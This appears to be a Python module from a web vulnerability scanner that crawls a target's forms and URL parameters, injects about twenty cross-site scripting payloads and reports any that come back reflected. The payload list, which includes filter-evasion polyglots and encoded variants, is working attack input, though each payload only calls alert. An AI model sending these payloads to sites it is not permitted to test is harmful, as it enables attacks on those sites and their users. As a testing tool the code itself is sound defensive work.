#!/usr/bin/env python3
"""
XSS Vulnerability Scanner
Author: Nitin Dhurve
"""

import asyncio
from urllib.parse import urlparse, parse_qs, urlencode
from bs4 import BeautifulSoup
import re

from core.scanner import Scanner

class XSScanner(Scanner):
    """Cross-Site Scripting Scanner"""
    
    def __init__(self, target, config=None):
        super().__init__(target, config)
        self.payloads = self.load_payloads()
        
    def load_payloads(self):
        """Load XSS payloads"""
        return [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "\"><script>alert('XSS')</script>",
            "javascript:alert('XSS')",
            "<svg/onload=alert('XSS')>",
            "'-alert('XSS')-'",
            "\"-alert('XSS')-\"",
            "<ScRiPt>alert('XSS')</ScRiPt>",
            "%3Cscript%3Ealert('XSS')%3C/script%3E",
            "';alert('XSS');//",
            "<body onload=alert('XSS')>",
            "<input onfocus=alert('XSS') autofocus>",
            "<details open ontoggle=alert('XSS')>",
            "<svg><script>alert('XSS')</script>",
            "<svg onload=alert('XSS')>",
            "<iframe src=javascript:alert('XSS')>",
            "<math><mtext><h1><a><h6></a></h6></h1></mtext></math><svg onload=alert(1)>",
            "javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/\"/+/onmouseover=1/+/[*/[]/+alert(1)//'>",
            "\"'--></style></script><svg onload=alert('XSS')>",
            "<svg onload=alert&#40'XSS'&#41>"
        ]
    
    async def scan(self):
        """Scan for XSS vulnerabilities"""
        print(f"[*] Scanning {self.target} for XSS vulnerabilities...")
        
        # First, crawl for forms and parameters
        forms = await self.find_forms()
        
        for form in forms:
            result = await self.test_form(form)
            if result:
                self.add_result(
                    vuln_type='XSS',
                    severity='high',
                    url=result['url'],
                    payload=result['payload'],
                    description=f"Reflected XSS found in form at {result['url']}"
                )
        
        # Test URL parameters
        params = await self.find_parameters()
        for param in params:
            result = await self.test_parameter(param)
            if result:
                self.add_result(
                    vuln_type='XSS',
                    severity='high',
                    url=result['url'],
                    payload=result['payload'],
                    description=f"Reflected XSS found in parameter '{param['name']}'"
                )
        
        return self.results
    
    async def find_forms(self):
        """Find all forms on the page"""
        forms = []
        response = await self.request(self.target)
        
        if 'text' in response:
            soup = BeautifulSoup(response['text'], 'html.parser')
            for form in soup.find_all('form'):
                form_info = {
                    'action': form.get('action', ''),
                    'method': form.get('method', 'get').upper(),
                    'inputs': []
                }
                
                # Get full URL
                if form_info['action'].startswith('http'):
                    form_info['url'] = form_info['action']
                else:
                    form_info['url'] = self.base_url + form_info['action']
                
                # Find inputs
                for input_tag in form.find_all('input'):
                    input_info = {
                        'name': input_tag.get('name'),
                        'type': input_tag.get('type', 'text'),
                        'value': input_tag.get('value', '')
                    }
                    if input_info['name']:
                        form_info['inputs'].append(input_info)
                
                if form_info['inputs']:
                    forms.append(form_info)
        
        return forms
    
    async def find_parameters(self):
        """Find URL parameters"""
        params = []
        parsed = urlparse(self.target)
        
        if parsed.query:
            query_params = parse_qs(parsed.query)
            for name, values in query_params.items():
                params.append({
                    'name': name,
                    'value': values[0] if values else '',
                    'url': self.target
                })
        
        # Also check for common parameter names
        common_params = ['id', 'page', 'search', 'q', 'query', 's', 'category', 
                        'product', 'view', 'action', 'file', 'document', 'folder',
                        'name', 'user', 'email', 'comment', 'message']
        
        for param in common_params:
            test_url = f"{self.target}?{param}=test"
            response = await self.request(test_url)
            if response.get('status') == 200:
                params.append({
                    'name': param,
                    'value': 'test',
                    'url': test_url
                })
        
        return params
    
    async def test_form(self, form):
        """Test a form for XSS"""
        for payload in self.payloads[:5]:  # Test first 5 payloads for speed
            data = {}
            for input_field in form['inputs']:
                if input_field['type'] in ['text', 'search', 'textarea', 'hidden']:
                    data[input_field['name']] = payload
            
            if not data:
                continue
            
            try:
                if form['method'] == 'POST':
                    response = await self.request(form['url'], method='POST', data=data)
                else:
                    response = await self.request(form['url'], params=data)
                
                if 'text' in response and payload in response['text']:
                    return {
                        'url': form['url'],
                        'payload': payload,
                        'method': form['method']
                    }
            except:
                continue
        
        return None
    
    async def test_parameter(self, param):
        """Test a URL parameter for XSS"""
        for payload in self.payloads[:5]:
            # Replace parameter value with payload
            parsed = urlparse(param['url'])
            query_params = parse_qs(parsed.query)
            
            if param['name'] in query_params:
                query_params[param['name']] = [payload]
            else:
                query_params[param['name']] = [payload]
            
            # Rebuild URL
            new_query = urlencode(query_params, doseq=True)
            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"
            
            response = await self.request(test_url)
            
            if 'text' in response and payload in response['text']:
                # Check if it's actually executed or just reflected
                if re.search(r'<script>.*?</script>', response['text'], re.IGNORECASE):
                    return {
                        'url': test_url,
                        'payload': payload
                    }
        
        return None
